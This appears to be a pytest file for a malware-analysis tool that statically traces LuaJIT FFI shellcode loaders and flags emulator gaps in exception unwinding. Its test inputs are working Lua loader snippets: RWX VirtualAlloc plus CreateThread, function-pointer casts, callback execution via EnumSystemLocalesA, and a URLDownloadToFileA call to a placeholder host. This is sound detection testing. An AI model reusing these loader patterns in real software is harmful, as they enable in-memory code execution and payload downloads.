"""LuaJIT FFI followed statically (VirtualAlloc + ffi.copy + CreateThread / ffi.cast), and the trace note on
exception unwinding the emulator does not do."""
from __future__ import annotations

import zipfile
from pathlib import Path

from docutracex.dynamic import trace
from docutracex.parsers import genscript
from docutracex.resolve import dyn_eval

ROOT = Path(__file__).resolve().parent.parent
LUA = dyn_eval.resolver("Lua")


def _loads(code: str) -> list:
    return [st for st in LUA(code, "t").stages if st.kind == "load"]


def test_copy_into_virtualalloc_and_thread() -> None:
    st = _loads('local ffi = require("ffi")\nlocal C = ffi.C\n'
                'local m = C.VirtualAlloc(nil, 4, 0x3000, 0x40)\nffi.copy(m, "\\x90\\x90\\x00\\xc3", 4)\n'
                'C.CreateThread(nil, 0, m, nil, 0, nil)')
    assert [(s.sink, s.data) for s in st] == [("ffi C.CreateThread", b"\x90\x90\x00\xc3")]   # zeros kept


def test_bytes_written_one_by_one_and_called_through_a_cast() -> None:
    st = _loads('local ffi = require "ffi"\nlocal b = ffi.new("uint8_t[?]", 3)\n'
                'for i = 0, 2 do b[i] = ({0x4D, 0x5A, 0x90})[i + 1] end\n'
                'local f = ffi.cast("void(*)()", b)\nf()')
    assert st and st[0].data.startswith(b"MZ\x90") and st[0].sink == "ffi.cast(function pointer)()"


def test_loaded_library_callback_and_download() -> None:
    s = LUA('local ffi = require("ffi")\nlocal k32 = ffi.load("kernel32")\nlocal u = ffi.load("urlmon")\n'
            'local m = k32.VirtualAlloc(nil, 2, 0x3000, 0x40)\nk32.RtlMoveMemory(m, "\\xcc\\xc3", 2)\n'
            'k32.EnumSystemLocalesA(m, 0)\n'
            'u.URLDownloadToFileA(nil, "https://a.example/x.bin", "C:\\\\x.bin", 0, nil)', "t")
    assert [(x.sink, x.data) for x in s.stages if x.kind == "load"] == [("ffi kernel32.EnumSystemLocalesA", b"\xcc\xc3")]
    assert s.downloads[0]["url"] == "https://a.example/x.bin"


def test_sample(tmp_path: Path) -> None:
    with zipfile.ZipFile(ROOT / "samples" / "samples.zip") as z:
        data = z.read("other-scripts/sample_lua_ffi_loader.lua", pwd=b"infected")
    p = tmp_path / "visor.lua"
    p.write_bytes(data)
    r = genscript.analyze(p)
    rules = {f["rule"] for f in r["findings"]}
    assert {"script_shellcode_loader", "lua_resolved_stages", "lua_resolved_download"} <= rules
    stages = r["scripts"][0]["decoded_stages"]
    import base64
    assert any(base64.b64decode(st.get("data_b64") or "").startswith(b"MZ inert") for st in stages)


def test_unwinding_highlight(tmp_path: Path) -> None:
    t = trace.build({"tool": "speakeasy", "report": {}, "stubbed": {"ntdll.RtlUnwindEx": 1, "msvcrt.x": 2}}, tmp_path)
    assert any("exception unwinding is not emulated (ntdll.RtlUnwindEx)" in h["text"] for h in t["highlights"])
    t = trace.build({"tool": "speakeasy", "report": {}, "stubbed": {"msvcrt.x": 2}}, tmp_path)
    assert not any("unwinding" in h["text"] for h in t["highlights"])

